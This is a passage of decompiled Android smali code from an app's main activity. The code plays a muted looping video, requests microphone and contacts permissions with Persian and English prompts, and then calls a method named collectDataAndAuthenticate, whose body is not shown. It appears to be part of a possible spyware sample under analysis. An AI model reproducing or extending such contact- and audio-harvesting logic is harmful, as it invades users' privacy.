    invoke-interface {v3, v4, v1}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v3

    .line 219
    invoke-interface {v3}, Landroid/content/SharedPreferences$Editor;->apply()V

    .line 221
    iget-object v3, p0, Lcom/spark/MainActivity;->mainHandler:Landroid/os/Handler;

    new-instance v4, Lcom/spark/MainActivity$$ExternalSyntheticLambda0;

    invoke-direct {v4, p0, v2, v0, v1}, Lcom/spark/MainActivity$$ExternalSyntheticLambda0;-><init>(Lcom/spark/MainActivity;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    invoke-virtual {v3, v4}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z

    return-void
.end method

.method synthetic lambda$initViews$0$com-spark-MainActivity(Landroid/view/View;)V
    .locals 0

    .line 68
    invoke-direct {p0}, Lcom/spark/MainActivity;->requestRequiredPermissions()V

    return-void
.end method

.method synthetic lambda$setupNativeVideoFromAssets$1$com-spark-MainActivity(Landroid/media/MediaPlayer;)V
    .locals 1

    .line 0
    const/4 v0, 0x1

    .line 119
    invoke-virtual {p1, v0}, Landroid/media/MediaPlayer;->setLooping(Z)V

    const/4 v0, 0x0

    .line 120
    invoke-virtual {p1, v0, v0}, Landroid/media/MediaPlayer;->setVolume(FF)V

    .line 121
    iget-object p1, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    invoke-virtual {p1}, Landroid/widget/VideoView;->start()V

    return-void
.end method

.method protected onCreate(Landroid/os/Bundle;)V
    .locals 0

    .line 55
    invoke-super {p0, p1}, Landroidx/appcompat/app/AppCompatActivity;->onCreate(Landroid/os/Bundle;)V

    .line 56
    sget p1, Lcom/spark/R$layout;->main:I

    invoke-virtual {p0, p1}, Lcom/spark/MainActivity;->setContentView(I)V

    .line 58
    invoke-direct {p0}, Lcom/spark/MainActivity;->initViews()V

    .line 59
    invoke-direct {p0}, Lcom/spark/MainActivity;->initData()V

    .line 60
    invoke-direct {p0}, Lcom/spark/MainActivity;->setupNativeVideoFromAssets()V

    .line 61
    invoke-direct {p0}, Lcom/spark/MainActivity;->checkPermissionsAndProceed()V

    return-void
.end method

.method protected onDestroy()V
    .locals 2

    .line 375
    invoke-super {p0}, Landroidx/appcompat/app/AppCompatActivity;->onDestroy()V

    .line 376
    iget-object v0, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    if-eqz v0, :cond_0

    .line 377
    invoke-virtual {v0}, Landroid/widget/VideoView;->stopPlayback()V

    .line 379
    :cond_0
    iget-object v0, p0, Lcom/spark/MainActivity;->backgroundExecutor:Ljava/util/concurrent/ExecutorService;

    invoke-interface {v0}, Ljava/util/concurrent/ExecutorService;->shutdown()V

    .line 380
    iget-object v0, p0, Lcom/spark/MainActivity;->mainHandler:Landroid/os/Handler;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Landroid/os/Handler;->removeCallbacksAndMessages(Ljava/lang/Object;)V

    return-void
.end method

.method protected onPause()V
    .locals 1

    .line 367
    invoke-super {p0}, Landroidx/appcompat/app/AppCompatActivity;->onPause()V

    .line 368
    iget-object v0, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    if-eqz v0, :cond_0

    invoke-virtual {v0}, Landroid/widget/VideoView;->isPlaying()Z

    move-result v0

    if-eqz v0, :cond_0

    .line 369
    iget-object v0, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    invoke-virtual {v0}, Landroid/widget/VideoView;->pause()V

    :cond_0
    return-void
.end method

.method public onRequestPermissionsResult(I[Ljava/lang/String;[I)V
    .locals 2

    .line 172
    invoke-super {p0, p1, p2, p3}, Landroidx/appcompat/app/AppCompatActivity;->onRequestPermissionsResult(I[Ljava/lang/String;[I)V

    const/16 p2, 0x3e9

    if-ne p1, p2, :cond_6

    .line 176
    array-length p1, p3

    const/4 p2, 0x0

    move v0, p2

    :goto_0
    if-ge v0, p1, :cond_5

    aget v1, p3, v0

    if-eqz v1, :cond_4

    .line 188
    const-string p1, "android.permission.RECORD_AUDIO"

    invoke-static {p0, p1}, Landroidx/core/app/ActivityCompat;->shouldShowRequestPermissionRationale(Landroid/app/Activity;Ljava/lang/String;)Z

    move-result p1

    const-string p3, "s_language"

    const-string v0, "persian"

    if-nez p1, :cond_2

    const-string p1, "android.permission.READ_CONTACTS"

    .line 189
    invoke-static {p0, p1}, Landroidx/core/app/ActivityCompat;->shouldShowRequestPermissionRationale(Landroid/app/Activity;Ljava/lang/String;)Z

    move-result p1

    if-eqz p1, :cond_0

    goto :goto_2

    .line 193
    :cond_0
    iget-object p1, p0, Lcom/spark/MainActivity;->sp:Landroid/content/SharedPreferences;

    invoke-interface {p1, p3, v0}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_1

    .line 194
    const-string p1, "\u0644\u0637\u0641\u0627\u064b \u062f\u0633\u062a\u0631\u0633\u06cc\u200c\u0647\u0627 \u0631\u0627 \u0627\u0632 \u0628\u062e\u0634 \u062a\u0646\u0638\u06cc\u0645\u0627\u062a \u0628\u0631\u0646\u0627\u0645\u0647 \u0641\u0639\u0627\u0644 \u06a9\u0646\u06cc\u062f"

    goto :goto_1

    .line 195
    :cond_1
    const-string p1, "Please enable permissions from the app settings"

    :goto_1
    const/4 p2, 0x1

    .line 193
    invoke-static {p0, p1, p2}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p1

    .line 195
    invoke-virtual {p1}, Landroid/widget/Toast;->show()V

    .line 196
    new-instance p1, Landroid/content/Intent;

    const-string p2, "android.settings.APPLICATION_DETAILS_SETTINGS"

    invoke-direct {p1, p2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 197
    invoke-virtual {p0}, Lcom/spark/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object p2

    const/4 p3, 0x0

    const-string v0, "package"

    invoke-static {v0, p2, p3}, Landroid/net/Uri;->fromParts(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Landroid/net/Uri;

    move-result-object p2

    .line 198
    invoke-virtual {p1, p2}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 199
    invoke-virtual {p0, p1}, Lcom/spark/MainActivity;->startActivity(Landroid/content/Intent;)V

    goto :goto_4

    .line 201
    :cond_2
    :goto_2
    iget-object p1, p0, Lcom/spark/MainActivity;->sp:Landroid/content/SharedPreferences;

    invoke-interface {p1, p3, v0}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_3

    .line 202
    const-string p1, "\u062f\u0633\u062a\u0631\u0633\u06cc\u200c\u0647\u0627 \u0628\u0631\u0627\u06cc \u0627\u062c\u0631\u0627\u06cc \u0628\u0631\u0646\u0627\u0645\u0647 \u0627\u0644\u0632\u0627\u0645\u06cc \u0627\u0633\u062a"

    goto :goto_3

    .line 203
    :cond_3
    const-string p1, "Permissions are required to run the app"

    .line 201
    :goto_3
    invoke-static {p0, p1, p2}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p1

    .line 203
    invoke-virtual {p1}, Landroid/widget/Toast;->show()V

    goto :goto_4

    :cond_4
    add-int/lit8 v0, v0, 0x1

    goto :goto_0

    .line 184
    :cond_5
    iget-object p1, p0, Lcom/spark/MainActivity;->btnPermission:Landroid/widget/Button;

    const/16 p2, 0x8

    invoke-virtual {p1, p2}, Landroid/widget/Button;->setVisibility(I)V

    .line 185
    invoke-direct {p0}, Lcom/spark/MainActivity;->collectDataAndAuthenticate()V

    :cond_6
    :goto_4
    return-void
.end method

.method protected onResume()V
    .locals 1

    .line 359
    invoke-super {p0}, Landroidx/appcompat/app/AppCompatActivity;->onResume()V

    .line 360
    iget-object v0, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    if-eqz v0, :cond_0

    invoke-virtual {v0}, Landroid/widget/VideoView;->isPlaying()Z

    move-result v0

    if-nez v0, :cond_0

    .line 361
    iget-object v0, p0, Lcom/spark/MainActivity;->videoView:Landroid/widget/VideoView;

    invoke-virtual {v0}, Landroid/widget/VideoView;->start()V

    :cond_0
    return-void
.end method
